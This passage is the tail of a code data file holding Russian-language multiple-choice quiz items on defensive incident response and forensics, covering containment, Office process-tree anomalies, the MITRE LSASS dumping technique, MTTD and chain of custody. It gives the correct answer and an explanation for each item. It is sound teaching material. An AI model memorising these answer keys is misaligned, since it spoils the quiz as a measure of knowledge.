      id: 'q15_10',
      question: 'Какое действие Blue Team является первоочередным на фазе сдерживания (Containment) по стандарту NIST SP 800-61 (r2 / Rev. 3) и SANS PICERL при обнаружении заражения?',
      options: [
        'Сетевая изоляция скомпрометированного узла (Network Isolation) без отключения электропитания',
        'Удаление всех файлов операционной системы',
        'Отправка уведомления в СМИ',
        'Переустановка операционной системы'
      ],
      correctIndex: 0,
      explanation: 'Сетевая изоляция останавливает распространение угрозы, сохраняя возможность исследования системы в ОЗУ.',
      topicTags: ['incident-response', 'containment', 'nist']
    },
    {
      id: 'q15_11',
      question: 'Какая аномалия в дереве процессов Windows однозначно указывает на запуск вредоносного вложения офисного документа?',
      options: [
        'Процесс офисного пакета (WINWORD.EXE или EXCEL.EXE) порождает командный интерпретатор (powershell.exe или cmd.exe)',
        'Процесс explorer.exe запускает блокнот notepad.exe',
        'Процесс svchost.exe запускает системную службу печати',
        'Процесс chrome.exe создает дочерний процесс chrome.exe'
      ],
      correctIndex: 0,
      explanation: 'Легитимный Word не должен порождать командные интерпретаторы; такой запуск свидетельствует о работе макроса или эксплойта.',
      topicTags: ['process-tree', 'phishing', 'dfir']
    },
    {
      id: 'q15_12',
      question: 'Какая техника матрицы MITRE ATT&CK описывает атаку извлечения учетных данных из памяти LSASS (T1003.001)?',
      options: [
        'OS Credential Dumping: LSASS Memory',
        'Brute Force: Password Spraying',
        'Exploitation for Privilege Escalation',
        'Network Service Scanning'
      ],
      correctIndex: 0,
      explanation: 'T1003.001 классифицирует выгрузку секретов и хэшей из адресного пространства процесса Local Security Authority Subsystem Service.',
      topicTags: ['mitre-attack', 'credential-access', 'lsass']
    },
    {
      id: 'q15_13',
      question: 'Что означает метрика MTTD (Mean Time to Detect) в оценке зрелости Центра мониторинга кибербезопасности (SOC)?',
      options: [
        'Среднее время от момента проникновения злоумышленника в инфраструктуру до обнаружения инцидента аналитиками',
        'Время восстановления резервной копии базы данных',
        'Время установки обновлений безопасности Windows Update',
        'Количество ложных срабатываний в смену'
      ],
      correctIndex: 0,
      explanation: 'MTTD (Mean Time to Detect) измеряет среднюю задержку между началом вторжения и фиксацией алерта средствами мониторинга.',
      topicTags: ['soc-metrics', 'mttd', 'siem']
    },
    {
      id: 'q15_14',
      question: 'Какая фаза реагирования на инциденты (SANS PICERL / NIST SP 800-61r2) посвящена устранению системных уязвимостей и удалению бэкдоров после завершения активной фазы атаки?',
      options: [
        'Eradication (Искоренение)',
        'Preparation (Подготовка)',
        'Detection (Обнаружение)',
        'Containment (Сдерживание)'
      ],
      correctIndex: 0,
      explanation: 'Фаза Eradication включает полное удаление артефактов злоумышленника и устранение первопричины уязвимости.',
      topicTags: ['nist', 'incident-response', 'eradication']
    },
    {
      id: 'q15_15',
      question: 'Какая юридическая процедура (Chain of Custody) обеспечивает допустимость цифровых улик (дампов дисков и ОЗУ) в суде?',
      options: [
        'Непрерывная фиксация каждого перемещения улик, вычисление криптографических хэшей (SHA-256) сразу после снятия дампа и протоколирование доступа',
        'Хранение файлов на общедоступном сетевом диске',
        'Архивирование файлов с паролем "12345"',
        'Удаление исходных носителей после копирования'
      ],
      correctIndex: 0,
      explanation: 'Chain of Custody документально подтверждает, что электронные улики не были модифицированы с момента их изъятия.',
      topicTags: ['chain-of-custody', 'dfir', 'digital-evidence']
    }
  ]
};
